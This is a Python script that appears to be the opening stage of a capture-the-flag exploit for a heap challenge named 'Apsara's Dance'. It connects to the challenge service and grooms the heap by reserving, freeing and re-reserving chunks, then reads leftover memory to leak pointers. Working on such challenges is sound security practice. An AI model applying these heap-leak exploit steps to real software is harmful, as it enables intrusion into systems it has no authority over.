#!/usr/bin/env python3
import socket, ssl, time, struct, sys, subprocess, os

class Conn:
    def __init__(self, host=None, port=None, local_bin=None):
        self.buf = b""
        if local_bin:
            a, b = socket.socketpair()
            self.p = subprocess.Popen([local_bin], stdin=b.fileno(), stdout=b.fileno(),
                                      stderr=b.fileno(), close_fds=True, preexec_fn=os.setsid)
            b.close()
            self.s = a
        else:
            raw = socket.create_connection((host, port), timeout=15)
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            self.s = ctx.wrap_socket(raw, server_hostname=host)
        self.s.settimeout(20)

    def _fill(self):
        d = self.s.recv(4096)
        if not d:
            raise EOFError("closed")
        self.buf += d

    def recvuntil(self, tok, timeout=20):
        end = time.time() + timeout
        while tok not in self.buf:
            if time.time() > end:
                raise TimeoutError(f"recvuntil {tok!r} missing; tail={self.buf[-200:]!r}")
            self._fill()
        i = self.buf.index(tok) + len(tok)
        out, self.buf = self.buf[:i], self.buf[i:]
        return out

    def recvn(self, n, timeout=20):
        end = time.time() + timeout
        while len(self.buf) < n:
            if time.time() > end:
                raise TimeoutError(f"recvn {n} have {len(self.buf)}")
            self._fill()
        out, self.buf = self.buf[:n], self.buf[n:]
        return out

    def send(self, data):
        if isinstance(data, str): data = data.encode()
        self.s.sendall(data)

    def sendline(self, data):
        if isinstance(data, str): data = data.encode()
        self.send(data + b"\n")

    def close(self):
        try: self.s.close()
        except: pass
        try: self.p.kill()
        except: pass

def menu(c): c.recvuntil(b"> ")

def reserve(c, name, size):
    menu(c); c.sendline(b"1")
    c.recvuntil(b"Carver name: ")
    c.sendline(name if isinstance(name, bytes) else name.encode())
    c.recvuntil(b"How many moves in the sequence: ")
    c.sendline(str(size))
    c.recvuntil(b"Reserved '")
    c.recvuntil(b"' as sequence #")
    tag = int(c.recvuntil(b".\n").strip().rstrip(b"."))
    return tag

def rehearse(c, tag, size):
    menu(c); c.sendline(b"2")
    c.recvuntil(b"Ledger tag: "); c.sendline(str(tag))
    c.recvuntil(b"<")
    name = c.recvuntil(b"> ")[:-2]
    data = c.recvn(size)
    c.recvuntil(b"\n")
    return name, data

def engrave(c, tag, data):
    menu(c); c.sendline(b"3")
    c.recvuntil(b"Ledger tag: "); c.sendline(str(tag))
    c.recvuntil(b"Engrave the moves: ")
    c.send(data)
    c.recvuntil(b" moves.\n")

def accent(c, tag, data):
    menu(c); c.sendline(b"4")
    c.recvuntil(b"Ledger tag: "); c.sendline(str(tag))
    c.recvuntil(b"Re-time the moves: ")
    c.send(data)
    c.recvuntil(b" moves.\n")

def retire(c, tag):
    menu(c); c.sendline(b"5")
    c.recvuntil(b"Ledger tag: "); c.sendline(str(tag))
    c.recvuntil(b"Retired.\n")

def entwine(c, t1, t2):
    menu(c); c.sendline(b"6")
    c.recvuntil(b"First tag: "); c.sendline(str(t1))
    c.recvuntil(b"Second tag: "); c.sendline(str(t2))
    return c.recvuntil(b".\n")

if __name__ == "__main__":
    mode = sys.argv[1] if len(sys.argv) > 1 else "remote"
    if mode == "local":
        c = Conn(local_bin="./chal")
    else:
        c = Conn("apsara-dance-7cdf0c2703b9.35-240-188-210.sslip.io", 1337)
    c.recvuntil(b"=== Apsara's Dance ===")
    print("[+] connected")
    tA = reserve(c, b"AAAAAAAA", 0x420)
    tG = reserve(c, b"GUARD", 0x20)
    print("tags", tA, tG)
    retire(c, tA)
    tA2 = reserve(c, b"BBBBBBBB", 0x420)
    print("retag", tA2)
    name, data = rehearse(c, tA2, 0x20)
    print("name", name, "leak", data.hex())
    for i in range(0, 0x20, 8):
        print(hex(i), hex(struct.unpack("<Q", data[i:i+8])[0]))
    c.close()
